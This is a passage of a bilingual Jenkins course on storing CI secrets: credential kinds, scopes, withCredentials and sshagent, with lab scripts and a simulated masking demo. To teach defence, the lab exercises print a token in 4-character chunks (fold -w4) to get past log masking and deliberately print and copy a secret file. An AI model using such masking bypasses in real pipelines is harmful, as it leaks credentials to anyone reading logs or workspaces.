<li><strong>Nếu</strong> mất <code>master.key</code>? Job còn, bí mật không giải mã được, phải nhập lại. Bản kiểm kê cho bạn biết phải xin lại những gì từ ai.</li>
<li><strong>Nếu</strong> build thử vô tình dùng khoá production? Trên cuongthai.com ngày 10/10/2026, chạy test và dev ở máy cá nhân với khoá R2 thật đã để rác test trên bucket (thùng lưu tệp) production, phải dọn tay 98 tệp. Đó không phải CI, nhưng cùng một lỗi sẽ lặp lại nếu pipeline test được cấp credential production. Đặt tên theo môi trường và chỉ cấp đúng cái cần.</li>
</ul>
<div class="callout danger"><p><strong>Góc kẻ xấu:</strong> kẻ tấn công không cần phá mã hoá. Họ nhắm vào chỗ bí mật đã được mở: một dòng trong Jenkinsfile, một thư viện bị cài mã độc chạy trong lúc test, hoặc chính controller (CVE-2024-23897, đọc tệp tuỳ ý qua CLI, xem <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">bài 1.3</a>). Phòng: review mọi thay đổi Jenkinsfile và <code>ci/</code>, cấp ít bí mật cho ít stage, vá controller và plugin.</p></div>

<h3>Với cuongthai.com thì sao?</h3>
<div class="note-ct"><p>Hiện nay bí mật lúc chạy của cuongthai.com nằm trong tệp <code>.env</code> trên VPS, deploy bằng một script chạy tay, GitHub Actions chủ yếu lo lint và kiểm kiểu. Bí mật của ứng dụng không phải đi qua CI. Với một người vận hành một VPS, cách đó vẫn đủ: CI cầm càng ít khoá production thì càng ít thứ lộ được từ CI. Dù vậy, job dọn đĩa VPS chạy theo lịch trên GitHub Actions là một chỗ CI chạm tới máy chủ, nên quyền nó dùng cũng đáng được ghi vào bản kiểm kê. Kho credentials của Jenkins đáng dùng khi: pipeline phải tự deploy; nhiều người hoặc nhiều repo cần chung một khoá mà không được xem giá trị; cần đổi khoá ở một chỗ; cần biết job nào được dùng khoá nào.</p></div>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>Jenkinsfile nằm trong repo, chỉ chứa ID; thay đổi được review như mã.</li>
<li>ID có quy ước, thường gồm dự án, môi trường, mục đích.</li>
<li>Credential đặt theo folder của đội; khoá production tách khỏi job build thường.</li>
<li>Intern thường không có quyền xem hay tạo credential production. Bạn nhờ người có quyền tạo, rồi dùng ID họ đưa. Đừng xin giá trị qua chat.</li>
<li>Có người chịu trách nhiệm đổi khoá, và một cách ghi lại hạn (↪ <a href="/courses/authentication/learn?lessonSlug=auth-11-2-xoay-khoa">Authentication 11.2 — xoay khoá</a>).</li>
<li>Việc hay được giao: "pipeline đỏ vì thiếu credential" (so ID trong tệp với ID trong kho, đúng folder chưa) và "chuyển mật khẩu viết cứng vào kho" (kèm đề nghị đổi mật khẩu đó).</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1. (Intern/fresher) "Giấu bí mật trong Jenkins thế nào?"</strong> Trả lời mẫu: "Cất vào kho credentials, Jenkinsfile chỉ gọi ID qua <code>withCredentials</code> hoặc <code>credentials()</code>, lệnh <code>sh</code> viết nháy đơn." Hỏi tiếp: <em>vì sao không để trong biến <code>environment</code> viết sẵn?</em> Vì tệp nằm trong Git. Lỗi hay gặp: nói "Jenkins mã hoá rồi nên an toàn tuyệt đối".</p>
<p><strong>2. (Intern/fresher) "Log đã hiện ****, còn gì phải lo?"</strong> Trả lời mẫu: "Che chỉ thay những dạng chuỗi mà bộ che biết trong log; biến đổi kiểu khác (vd đảo ngược, cắt từng đoạn) vẫn lọt, còn ghi ra tệp, lưu artifact (tệp kết quả build) hay gửi mạng thì không hề được che." Hỏi tiếp: <em>vậy ai là mối nguy?</em> Bất cứ ai viết được lệnh chạy trong build đó, kể cả qua thư viện phụ thuộc. Lỗi hay gặp: chỉ đề nghị "che thêm".</p>
<p><strong>3. (1–2 năm) "Một token bị commit nhầm rồi đã xoá. Bạn làm gì?"</strong> Trả lời mẫu: "Thu hồi và cấp lại ngay, cập nhật credential, kiểm nhật ký xem token cũ có bị dùng, rồi mới cân nhắc viết lại lịch sử và thêm bước dò bí mật." Hỏi tiếp: <em>vì sao viết lại lịch sử chưa đủ?</em> Vì đã có bản clone ở nơi bạn không kiểm soát. Lỗi hay gặp: bắt đầu bằng <code>git push --force</code>.</p>
<p><strong>4. (3+ năm) "Làm sao giảm số bí mật dài hạn trong CI?"</strong> Trả lời mẫu: "Kiểm kê theo nơi dùng và thời hạn; thay khoá cloud bằng danh tính liên kết; kho bí mật ngoài cho thứ cần đổi thường xuyên; phần còn lại thu hẹp quyền và folder." Hỏi tiếp: <em>cái gì không thay được bằng OIDC?</em> Đích không hiểu danh tính liên kết, như máy chủ SSH thường. Lỗi hay gặp: đề xuất dựng Vault mà không nói ai vận hành nó.</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Trong <code>jgc-lab/b41</code>, chạy <code>01-git-nho.mjs</code> và <code>02-che-khong-chan.mjs</code>. Nói thành lời vì sao <code>gitleaks dir</code> và <code>gitleaks git</code> ra hai số khác nhau.</li>
<li>Trong <code>buoc-xau.sh</code>, thêm vào cuối một dòng in token thành từng đoạn 4 ký tự: <code>printf '%s&#92;n' "$API_TOKEN" | fold -w4</code>. Đoán trước bộ che mô phỏng có che không, rồi chạy. Ghép các đoạn lại xem có ra nguyên token không.</li>
<li>Nghĩ thêm: đổi phép biến đổi thành Base64 thì bộ che mô phỏng cũng để lọt, nhưng plugin Credentials Binding thật có che dạng Base64. Bộ che trong bài chỉ là mô phỏng, đừng suy ra hành vi của Jenkins từ nó.</li>
<li>Sửa <code>Jenkinsfile.deploy</code>: thay dòng <code>DB_PASSWORD = …</code> bằng <code>DB_PASSWORD = credentials('labflow-db')</code>, thêm <code>labflow-db</code> và <code>labflow-registry</code> vào <code>kiem-ke.yaml</code>, chạy lại <code>03-doi-chieu-id.mjs</code>.</li>
<li>Làm phần "cất một token giả" trên Jenkins lab, xong thì xoá credential thử.</li>
</ol>
<p><strong>Đạt khi:</strong> chương trình 03 không còn dòng "THIẾU" hay "GHI CỨNG"; log mô phỏng in token thành các dòng 4 ký tự không bị che, ghép lại ra nguyên token; và log Jenkins của bạn hiện <code>****</code> ở chỗ token.</p></div>
<p>Bản kiểm kê vừa lập là đầu vào cho <strong>🛠 Mốc dự án 4</strong> ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-5-lab">lab chương 4</a>: pipeline LabFlow dùng credential mà không lọt log.</p>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Secret (bí mật)</span><span class="v">Giá trị mà ai cầm được là làm được việc: mật khẩu, token, khoá riêng.</span></div>
<div class="kv"><span class="k">Credential (thông tin đăng nhập được cất)</span><span class="v">Bản ghi trong Jenkins gồm ID, loại, phạm vi và phần bí mật.</span></div>
<div class="kv"><span class="k">Credential ID (mã định danh)</span><span class="v">Tên mà Jenkinsfile gọi; đã đặt thì không đổi.</span></div>
<div class="kv"><span class="k">Store / domain (kho / miền)</span><span class="v">Nơi chứa credential và ngăn bên trong nơi chứa.</span></div>
<div class="kv"><span class="k">Masking (che log)</span><span class="v">Thay giá trị bằng **** trong log; không ngăn việc mang giá trị đi.</span></div>
<div class="kv"><span class="k">Rotation (xoay, đổi khoá)</span><span class="v">Cấp khoá mới và thu hồi khoá cũ tại nơi cấp.</span></div>
<div class="kv"><span class="k">OIDC (OpenID Connect)</span><span class="v">Chứng minh danh tính bằng token ký sẵn để nhận quyền sống ngắn.</span></div>
<div class="kv"><span class="k">Federated identity (danh tính liên kết)</span><span class="v">Cloud tin token do Jenkins/GitLab cấp và đổi nó lấy quyền tạm, không cần lưu access key.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Sửa tệp không xoá được bí mật khỏi lịch sử Git: đổi khoá trước.</li>
<li>Che log chỉ xử lý chữ trong log; mã chạy trong build vẫn cầm giá trị thật.</li>
<li>Jenkinsfile chỉ ghi ID; giá trị nằm mã hoá trong kho trên controller.</li>
<li>Đặt ID có nghĩa ngay từ đầu vì không đổi được.</li>
<li>Trước khi thêm khoá dài hạn, hỏi: nó có cần sống lâu hơn một lần build không?</li>
<li>Nhận dự án lạ thì kiểm kê bí mật theo tên, môi trường, người giữ, không ghi giá trị.</li>
</ul>
<a class="link-card" href="https://www.jenkins.io/doc/book/using/using-credentials/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using credentials</span><span class="lc-sub">Các loại, phạm vi, kho System, miền mặc định và luật về ID.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/jenkinsfile/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using a Jenkinsfile</span><span class="lc-sub">Mục Handling credentials, gồm cảnh báo về nội suy chuỗi.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/credentials-binding/" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">Credentials Binding plugin</span><span class="lc-sub">withCredentials, việc che log và các cảnh báo bảo mật của plugin.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/variables/" target="_blank" rel="noopener">
  <span class="lc-ico">🗝️</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD variables</span><span class="lc-sub">Điều kiện để che và vì sao che không bảo đảm an toàn.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔍</span>
  <span class="lc-body"><span class="lc-title">gitleaks</span><span class="lc-sub">Cách cài, quét thư mục và quét lịch sử Git.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">GitHub Advisory — tj-actions/changed-files</span><span class="lc-sub">Bản ghi chính thức của CVE-2025-30066.</span></span>
</a>
</div>
`,
    },
    {
      title: "4.2 — Credential types, scopes and withCredentials|||4.2 — Loại credential, phạm vi và withCredentials",
      slug: "jgc-4-2-credentials",
      type: "LESSON",
      isFreePreview: true,
      description: "Chọn đúng loại credential, đặt đúng phạm vi và folder, gắn bằng withCredentials để pipeline Jenkins dùng bí mật trong đúng một khối.",
      content: `${SL('jgc-04-2')}
<div class="ml-en">
<span class="eyebrow">Chapter 4 · Lesson 4.2 · Credential types and scopes</span>
<h2>Pick the right kind, store it at the right level, open it in the right block: three decisions for every secret in Jenkins</h2>
<p class="lead">This lesson answers: which kind to use when you store a password, token, configuration file or SSH key in Jenkins, which jobs can see it depending on where you put it, and how to take it out with <code>withCredentials</code>. Afterwards you can fix a pipeline that fails with "credential not found" or "wrong kind", and you can split the store between teams with folders (containers for jobs).</p>

<p>First-week internship scene: you copy a deploy stage that works fine in the web team's job into the mobile team's job. The build fails and the log says the credential cannot be found, although you can "clearly see it in Jenkins". It does exist. It just sits at a level your job does not look at.</p>

<h3>Connecting to earlier lessons</h3>
<p>Recall from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-1-neu-da-hoc">lesson 4.1</a>: a credential is a record in a store on the controller (the Jenkins coordinating machine), the Jenkinsfile only calls it by its ID (identifier), and the <code>****</code> in a log does not stop a command in the build from carrying the value away.</p>
<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-6-1-che-bi-mat">GitHub Actions 6.1</a> (log masking) and <a href="/courses/deploy-vps/learn?lessonSlug=deploy-13-3-github-actions-deploy">Deploy VPS 13.3</a> (a separate SSH key for deploying). This lesson does not teach them again, it only places them in the Jenkins store.</p></div>
<p>One picture for the whole lesson: the credentials store is <strong>a building's key cabinet</strong>. The <em>kind</em> is the shape of the key (swipe card, metal key, PIN). <em>Scope and folders</em> are the floor the cabinet hangs on: a lobby cabinet serves the whole building, a third-floor cabinet only serves people who work there. <em><code>withCredentials</code></em> is the loan slip: you hold the key while doing one job, then hand it back.</p>

<h3>Four kinds you will meet (and one you meet now and then)</h3>
<p>When you click Add Credentials, the <strong>Kind</strong> box decides which fields the store asks for, and which <strong>binding</strong> (the operation that attaches a secret to a variable) the pipeline uses to get it back. With the wrong kind the value still saves, but the binding step fails.</p>
<table>
<thead><tr><th>Kind in the UI</th><th>Used for</th><th>Binding</th><th>What the variable holds</th></tr></thead>
<tbody>
<tr><td>Secret text</td><td>API token, personal access token</td><td><code>string</code></td><td>The string itself</td></tr>
<tr><td>Username with password</td><td>Image registry, Git over HTTPS, database account</td><td><code>usernamePassword</code> or <code>usernameColonPassword</code></td><td>Two variables, or one in the form <code>name:password</code></td></tr>
<tr><td>Secret file</td><td><code>.env</code>, kubeconfig (Kubernetes cluster login file), keystore (app signing key store)</td><td><code>file</code></td><td>The <strong>path</strong> to a temporary file</td></tr>
<tr><td>SSH Username with private key</td><td>SSH into a server, Git over SSH</td><td><code>sshUserPrivateKey</code></td><td>The <strong>path</strong> of the key file; optionally user name and passphrase (password of the key)</td></tr>
<tr><td>Certificate (PKCS#12)</td><td>Services that require a client certificate</td><td><code>certificate</code></td><td>Keystore path; optionally alias and password</td></tr>
</tbody>
</table>
<p>UI names can differ slightly between versions (the documentation writes "Username and password"). The binding names in code are the stable part.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Is the secret ONE string?</div><div class="lz-nsub">Secret text → <code>string</code>.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Is it a name + password PAIR?</div><div class="lz-nsub">Username with password → <code>usernamePassword</code>. Do not split it into two Secret texts.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Does the program want a FILE?</div><div class="lz-nsub">Secret file → <code>file</code>.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Is it a key for SSH?</div><div class="lz-nsub">SSH Username with private key → <code>sshUserPrivateKey</code> or <code>sshagent</code>.</div></div></div>
</div>
<div class="pitfall co-tieu-de"><p><strong>Trap — pasting a <code>.env</code> file or an SSH key into Secret text.</strong> Secret text is made for a short single-line string. A multi-line file pasted there easily loses its line breaks, and a program that needs a file path receives the content instead. Avoid it: content that is a file goes in Secret file; an SSH key goes in the SSH kind.</p></div>

<h3>withCredentials: borrow inside one block</h3>
<p><code>withCredentials</code> is a step provided by the Credentials Binding plugin (add-on). It takes a list of bindings, sets environment variables, runs what is inside the braces, and the variables are only valid there. Save this as <code>Jenkinsfile.bon-loai</code> ("four kinds"):</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('Bon loai') {
      steps {
        withCredentials([
          usernamePassword(credentialsId: 'labflow-registry',
                           usernameVariable: 'REG_USR', passwordVariable: 'REG_PSW'),
          string(credentialsId: 'labflow-thu-token', variable: 'API_TOKEN'),
          file(credentialsId: 'labflow-env', variable: 'ENV_FILE'),
          sshUserPrivateKey(credentialsId: 'labflow-vps-key',
                            keyFileVariable: 'SSH_KEY', usernameVariable: 'SSH_USER')
        ]) {
          sh '''
            set +x
            test -n "$REG_USR" &amp;&amp; test -n "$REG_PSW" &amp;&amp; echo "registry: du hai bien"
            printf %s "$API_TOKEN" | wc -c
            grep -c . "$ENV_FILE"
            ssh-keygen -y -f "$SSH_KEY" &gt; /dev/null &amp;&amp; echo "khoa SSH doc duoc"
          '''
        }
        sh 'echo "ngoai khoi: &#36;{API_TOKEN:-khong co}"'
      }
    }
  }
}</code></pre>
<p>(Not run in this lesson — the authoring machine has no Jenkins.) Read it top down:</p>
<ul>
<li><code>credentialsId</code> is the ID in the store. The other parameters (<code>variable</code>, <code>usernameVariable</code>, <code>keyFileVariable</code>…) are <strong>variable names you choose</strong>.</li>
<li>The <code>sh</code> block is in <strong>single quotes</strong> (three <code>'''</code>), so Groovy (the language of the Jenkinsfile) does not paste values into the command; the shell reads the variables itself. How double quotes leak is in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-3-ro-ri">lesson 4.3</a>.</li>
<li><code>set +x</code> stops the shell from echoing each command before running it. The plugin page advises starting scripts that handle secrets with this line.</li>
<li>With <code>file</code> and <code>sshUserPrivateKey</code> the variable holds a path. The path may show up as <code>****</code>; the file content is NOT masked, and <code>cat "&#36;ENV_FILE"</code> prints the whole secret to the log.</li>
</ul>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Resolve ID</span><span class="lz-d">Jenkins looks for a credential this job is allowed to see. None found, the build fails.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Prepare</span><span class="lz-d">Strings become environment variables; files and keys are copied to temporary files on the agent (build machine).</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Run block</span><span class="lz-d">Commands read the variables. Values of secret variables (string, password, file path) show as **** in the log; secret file and SSH key contents do not.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Leave block</span><span class="lz-d">The variables are gone and the temporary credential files are deleted at once. Anything your command copied elsewhere remains.</span></div>
</div>

<h3>Try it step by step: watch a binding block open and close</h3>
<p>The authoring machine has no Jenkins, so we simulate with Node. The real parts: bash scripts, a temporary file, and a fake "registry" listening on <code>127.0.0.1:20405</code>. You need the lab from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a> (Node 22 or newer; macOS, Linux or WSL on Windows). Create <code>jgc-lab/b42</code>. Save <code>dung.sh</code> (the step inside the block; the program output is in Vietnamese):</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Step INSIDE the binding block. The caller sets the variables.
set -euo pipefail

echo "mật khẩu registry: $REG_PSW"
printf 'user = "%s:%s"&#92;n' "$REG_USR" "$REG_PSW" |
  curl -sS --noproxy '*' --max-time 5 -o /dev/null -w 'registry trả HTTP %{http_code}&#92;n' -K - "$DICH"

echo "đường dẫn tệp: $ENV_FILE"
echo "số dòng trong tệp: $(grep -c . "$ENV_FILE")"
# Wrong ON PURPOSE, to see it: secret file contents are not masked
cat "$ENV_FILE"
cp "$ENV_FILE" ban-sao.env</code></pre>
<p>Note how the password reaches <code>curl</code>: through standard input with <code>-K -</code> (read configuration from stdin), not on the command line. Command-line arguments can be visible to other users of the same machine in the process list. Save <code>sau.sh</code> (the step outside the block):</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Step OUTSIDE the binding block.
set -euo pipefail
echo "REG_PSW ngoài khối: &#36;{REG_PSW:-&lt;không có&gt;}"
echo "ENV_FILE ngoài khối: &#36;{ENV_FILE:-&lt;không có&gt;}"
echo "ban-sao.env còn trong workspace, số dòng: $(grep -c . ban-sao.env)"</code></pre>
<p>And <code>02-vong-doi-binding.mjs</code> ("binding life cycle") plays Jenkins:</p>
<pre><code class="language-javascript">// SIMULATED life cycle of withCredentials. Shell, temporary file and HTTP request (127.0.0.1) are real.
import fs from 'node:fs';
import path from 'node:path';
import http from 'node:http';
import crypto from 'node:crypto';
import { spawn } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const CONG = 20405;
const day = (t) =&gt; fileURLToPath(new URL(t, import.meta.url));
const gia = () =&gt; 'gia-' + crypto.randomBytes(8).toString('hex'); // fake secret
const user = 'robot-ci';
const pass = gia();

// fake "registry": returns 200 only for the right user and password (HTTP Basic)
const dung = 'Basic ' + Buffer.from(&#96;&#36;{user}:&#36;{pass}&#96;).toString('base64');
const may = http.createServer((req, res) =&gt; {
  res.statusCode = req.headers.authorization === dung ? 200 : 401;
  res.end();
});

const chay = (tep, cwd, env) =&gt; new Promise((ok, hong) =&gt; {
  const p = spawn('bash', [tep], { cwd, env });
  let ra = '';
  p.stdout.on('data', (d) =&gt; { ra += d; });
  p.stderr.on('data', (d) =&gt; { ra += d; });
  p.on('close', (ma) =&gt; (ma === 0 ? ok(ra.trimEnd()) : hong(new Error(&#96;bước hỏng, mã &#36;{ma}&#96;))));
});

const ws = fs.mkdtempSync(day('tam-ws-'));
const khoTam = fs.mkdtempSync(day('tam-secret-')); // stands for the temporary folder next to the workspace
const hen = setTimeout(() =&gt; process.exit(1), 15000);

try {
  await new Promise((ok) =&gt; may.listen(CONG, '127.0.0.1', ok));
  const goc = { PATH: process.env.PATH };

  // entering the block: copy the secret file to a temporary file, set variables
  const tepEnv = path.join(khoTam, 'labflow.env');
  const khoaApp = 'khoa-bia-khong-duoc-che'; // fake value, fixed so it is easy to spot
  fs.writeFileSync(tepEnv, &#96;APP_KEY=&#36;{khoaApp}&#92;nMODE=lab&#92;n&#96;, { mode: 0o600 });
  const trong = { ...goc, REG_USR: user, REG_PSW: pass, ENV_FILE: tepEnv, DICH: &#96;http://127.0.0.1:&#36;{CONG}/v2/&#96; };
  // mask only the values of secret VARIABLES (password, file path), never file contents
  const che = (chu) =&gt; chu.replaceAll(pass, '****').replaceAll(tepEnv, '****');

  console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo mã nguồn credentials-binding-plugin');
  console.log('== bước trong khối');
  console.log(che(await chay(day('dung.sh'), ws, trong)).replace(/^/gm, '  '));

  // leaving the block: delete the temporary file at once, not at build end
  fs.rmSync(khoTam, { recursive: true, force: true });
  console.log('== ra khỏi khối');
  console.log(&#96;  tệp tạm của credential còn: &#36;{fs.existsSync(tepEnv) ? 'CÓ' : 'KHÔNG'}&#96;);

  console.log('== bước ngoài khối (môi trường không còn biến)');
  console.log(che(await chay(day('sau.sh'), ws, goc)).replace(/^/gm, '  '));

  const sao = fs.readFileSync(path.join(ws, 'ban-sao.env'), 'utf8');
  console.log(&#96;  bản sao do bước tự tạo còn nguyên khoá: &#36;{sao.includes(khoaApp) ? 'CÓ' : 'KHÔNG'}&#96;);
} finally {
  clearTimeout(hen);
  may.close();
  fs.rmSync(ws, { recursive: true, force: true });
  fs.rmSync(khoTam, { recursive: true, force: true });
}</code></pre>
<p>Run <code>node 02-vong-doi-binding.mjs</code>. Real output from the authoring machine:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo mã nguồn credentials-binding-plugin
== bước trong khối
  mật khẩu registry: ****
  registry trả HTTP 200
  đường dẫn tệp: ****
  số dòng trong tệp: 2
  APP_KEY=khoa-bia-khong-duoc-che
  MODE=lab
== ra khỏi khối
  tệp tạm của credential còn: KHÔNG
== bước ngoài khối (môi trường không còn biến)
  REG_PSW ngoài khối: &lt;không có&gt;
  ENV_FILE ngoài khối: &lt;không có&gt;
  ban-sao.env còn trong workspace, số dòng: 2
  bản sao do bước tự tạo còn nguyên khoá: CÓ</div>
<p>Read three things (the program prints Vietnamese). One: <code>registry trả HTTP 200</code> ("registry returned") while the password and the file path only show <code>****</code>, so the program still used the real value. Two: <code>cat</code> prints the line <code>APP_KEY=khoa-bia-khong-duoc-che</code> ("made-up key, not masked") in full. Masking matches the value of the variable (here the path), not what is inside the file. Three: as soon as the block is left, the temporary file is deleted and the variables are gone, but <code>ban-sao.env</code> ("copy"), which the step itself created, still holds the key. Jenkins does not know where you copied it.</p>
<table>
<thead><tr><th>Command in the block</th><th>What the log shows</th><th>Why</th></tr></thead>
<tbody>
<tr><td><code>echo "&#36;REG_PSW"</code></td><td><code>****</code></td><td>Value of a secret variable</td></tr>
<tr><td><code>echo "&#36;ENV_FILE"</code></td><td><code>****</code></td><td>The path is the value of the variable</td></tr>
<tr><td><code>cat "&#36;ENV_FILE"</code></td><td>The full file content</td><td>File content is not on the mask list</td></tr>
</tbody>
</table>
<p>The same holds for SSH keys: <code>cat "&#36;SSH_KEY"</code> prints the private key itself. Whether a user name is masked depends on whether the credential is marked to treat the user name as secret.</p>
<p>The simulation <strong>keeps</strong> these rules: variables live only inside the block, a secret file arrives as a path, the temporary file is removed when the block ends, values of secret variables are masked while file content is not. It <strong>leaves out</strong>: the real location of Jenkins temporary folders, the plugin's other masked forms, and Windows.</p>
<p>The step reference page says the file is deleted "when the build completes". The plugin source (<code>BindingStep</code>) cleans up as soon as the <code>withCredentials</code> block in a Pipeline ends; this lesson follows the source.</p>
<div class="callout warn"><p><strong>Three warnings from this step's documentation.</strong> (1) On a machine with several executors (slots that run builds in parallel), another build running on the same machine can read the secret file. (2) Calling <code>withCredentials</code> inside <code>dir()</code> (change working directory) can put the secret file where anyone browsing the job workspace (working folder) sees it; keep <code>withCredentials</code> outside <code>dir()</code>. (3) On Linux, other processes running under the same account can read environment variables.</p></div>

<h3>The shorter forms: credentials() in environment, and sshagent</h3>
<p>Declarative pipeline (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-1-cau-truc">lesson 2.1</a>) has a <code>credentials()</code> helper used in <code>environment</code>. Save as <code>Jenkinsfile.env</code>:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('Day anh') {
      environment {
        REGISTRY = credentials('labflow-registry')
      }
      steps {
        sh '''
          printf %s "$REGISTRY_PSW" |
            docker login registry.example.invalid -u "$REGISTRY_USR" --password-stdin
        '''
      }
    }
    stage('Deploy') {
      steps {
        sshagent(credentials: ['labflow-vps-key']) {
          sh 'ssh deploy@vps.example.invalid ./deploy.sh'
        }
      }
    }
  }
}</code></pre>
<p>(Not run in this lesson — it needs Jenkins, Docker and a real server; the <code>.invalid</code> domain intentionally does not exist.)</p>
<ul>
<li>For a username and password, one line <code>REGISTRY = credentials(…)</code> creates <strong>three variables</strong>: <code>REGISTRY</code> (as <code>name:password</code>), <code>REGISTRY_USR</code> and <code>REGISTRY_PSW</code>.</li>
<li>Per the Pipeline Syntax page (section <code>environment</code>), <code>credentials()</code> supports <strong>four kinds: Secret text, Username and password, Secret file, SSH with Private Key</strong>. For an SSH key, say <code>KEY = credentials('labflow-vps-key')</code>: <code>KEY</code> holds the path of the temporary key file, <code>KEY_USR</code> is the user name, <code>KEY_PSW</code> is the passphrase. Certificates use <code>withCredentials</code> (the Snippet Generator, a code helper inside Jenkins, writes it for you).</li>
<li><code>environment</code> at the top of <code>pipeline</code> is visible to <strong>every stage</strong>; inside a <code>stage</code>, only to that stage. Put it in the stage.</li>
<li><code>sshagent</code> (needs the SSH Agent plugin, and the <code>ssh-agent</code> executable on the agent) loads the key into a key-holding process, so <code>ssh</code> can use it without you handling a file path. It only accepts private-key credentials.</li>
</ul>
<p>Do not switch off server key checking (<code>StrictHostKeyChecking=no</code>) just to "make it run". That makes <code>ssh</code> accept a fake machine in the middle. Record the server key in <code>known_hosts</code> beforehand.</p>
<p>When you call <code>ssh -i</code> yourself, quote the variable. <code>nhap-nhay.sh</code> and <code>da-sua.sh</code> ("quoting" and "fixed") differ only in that (plus one <code>IdentitiesOnly</code> option):</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# The hurried version: the path variable is not quoted.
ssh -i $SSH_KEY "$SSH_USER@vps.example.invalid" true</code></pre>
<pre><code class="language-bash">#!/usr/bin/env bash
ssh -i "$SSH_KEY" -o IdentitiesOnly=yes "$SSH_USER@vps.example.invalid" true</code></pre>
<p><strong>shellcheck</strong> (a linter for shell scripts) really ran on the authoring machine, together with a re-read of the <code>kho.yaml</code> used in the next section (<code>03-kiem.mjs</code>; warning SC2154 is off because Jenkins sets those variables):</p>
<pre><code class="language-javascript">// REAL shellcheck on the lesson's scripts, and a re-read of kho.yaml with js-yaml.
import fs from 'node:fs';
import yaml from 'js-yaml';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const thuMuc = fileURLToPath(new URL('.', import.meta.url));
const d = yaml.load(fs.readFileSync(new URL('kho.yaml', import.meta.url), 'utf8'));
console.log(&#96;kho.yaml đọc được, khoá cấp cao: &#36;{Object.keys(d).join(', ')}&#96;);

for (const tep of ['dung.sh', 'sau.sh', 'da-sua.sh', 'nhap-nhay.sh']) {
  // SSH_KEY, SSH_USER... are set by Jenkins: silence "referenced but not assigned" (SC2154)
  const r = spawnSync('shellcheck', ['-e', 'SC2154', '-f', 'gcc', tep], { cwd: thuMuc, encoding: 'utf8' });
  console.log(&#96;shellcheck &#36;{tep}: mã thoát &#36;{r.status}&#96;);
  if (r.stdout.trim()) console.log(r.stdout.trimEnd().replace(/^/gm, '  '));
}</code></pre>
<div class="out">kho.yaml đọc được, khoá cấp cao: kho, jobs
shellcheck dung.sh: mã thoát 0
shellcheck sau.sh: mã thoát 0
shellcheck da-sua.sh: mã thoát 0
shellcheck nhap-nhay.sh: mã thoát 1
  nhap-nhay.sh:3:8: note: Double quote to prevent globbing and word splitting. [SC2086]</div>

<h3>Scope: System and Global</h3>
<p><strong>Scope</strong> answers: who may use this record.</p>
<table>
<thead><tr><th>Scope</th><th>Who can use it</th><th>Example</th><th>Where it can be created</th></tr></thead>
<tbody>
<tr><td><strong>System</strong></td><td>Jenkins itself; <strong>jobs cannot use it</strong></td><td>SSH key to connect agents, mail account</td><td>Only the root store (the System store)</td></tr>
<tr><td><strong>Global</strong></td><td>The place that holds it <strong>and everything below</strong></td><td>A token your pipeline needs</td><td>Root store, and folder stores</td></tr>
</tbody>
</table>
<p>The word "Global" misleads. In the root store it really means all of Jenkins. In the store of folder <code>doi-web</code> ("web team"), "global" only means <em>everything inside <code>doi-web</code></em>.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — leaving the agent connection key Global "for convenience".</strong> Then every pipeline can call it by ID, including a job that builds unknown branches, and obtain a key to the build machines themselves. Avoid it: what only Jenkins needs goes in System.</p></div>
<div class="callout warn"><p><strong>A domain is not a fence.</strong> A domain (a compartment inside a store) helps filter credentials by where they are used. The Credentials plugin documentation says domains are <em>not</em> intended to restrict access. To restrict, put the credential in the right folder.</p></div>

<h3>Folders to separate teams</h3>
